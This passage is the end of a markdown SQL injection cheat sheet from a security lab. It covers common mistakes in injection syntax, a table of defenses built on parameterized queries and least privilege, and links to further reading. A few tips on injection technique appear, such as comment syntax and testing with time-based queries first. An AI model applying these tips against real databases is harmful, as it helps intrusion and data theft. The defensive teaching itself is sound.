| Using `#` on non-MySQL databases | `#` is MySQL-only | Use `-- -` for portability |
| Quotes inside hex strings | Hex strings don't use quotes | `0x61646d696e` not `'0x61646d696e'` |
| Assuming stacked queries work | PHP's `mysql_query()` doesn't support them | Test with time-based first |

---

## Defense Reference

For each attack technique above, here is how to defend against it:

| Attack | Defense |
|--------|---------|
| All SQL injection | **Parameterized queries / prepared statements** — the ONLY complete fix |
| Authentication bypass | Parameterized queries + bcrypt password hashing |
| Data extraction | Parameterized queries + principle of least privilege |
| File read/write | Revoke `FILE` privilege, set `secure_file_priv` |
| Privilege escalation | Use dedicated app database user with minimal privileges |
| WAF bypass | WAFs are a layer, NOT a fix — always use parameterized queries |
| Blind injection | Parameterized queries (no difference in defense) |
| Second-order | Parameterize ALL queries, including those using data from the database |

**The golden rule:** Never build SQL queries by concatenating user input. Always use parameterized queries with `?` placeholders.

---

## Sources & Further Reading

- [PayloadsAllTheThings - MySQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md)
- [PortSwigger SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [Invicti SQL Injection Cheat Sheet](https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet/)
- [PentestMonkey MySQL SQLi Cheat Sheet](https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet)
- [OWASP SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP SQL Injection Bypassing WAF](https://owasp.org/www-community/attacks/SQL_Injection_Bypassing_WAF)
- [HackTricks - MySQL Injection](https://book.hacktricks.xyz/pentesting-web/sql-injection/mysql-injection)
- [Picus Security - JSON-Based WAF Bypass (2022)](https://www.picussecurity.com/resource/blog/waf-bypass-using-json-based-sql-injection-attacks)

---

*Part of [TripleThreat Security Lab](https://github.com/S1YOL/TripleThreat-Security-Lab). Don't be stupid with this stuff.*
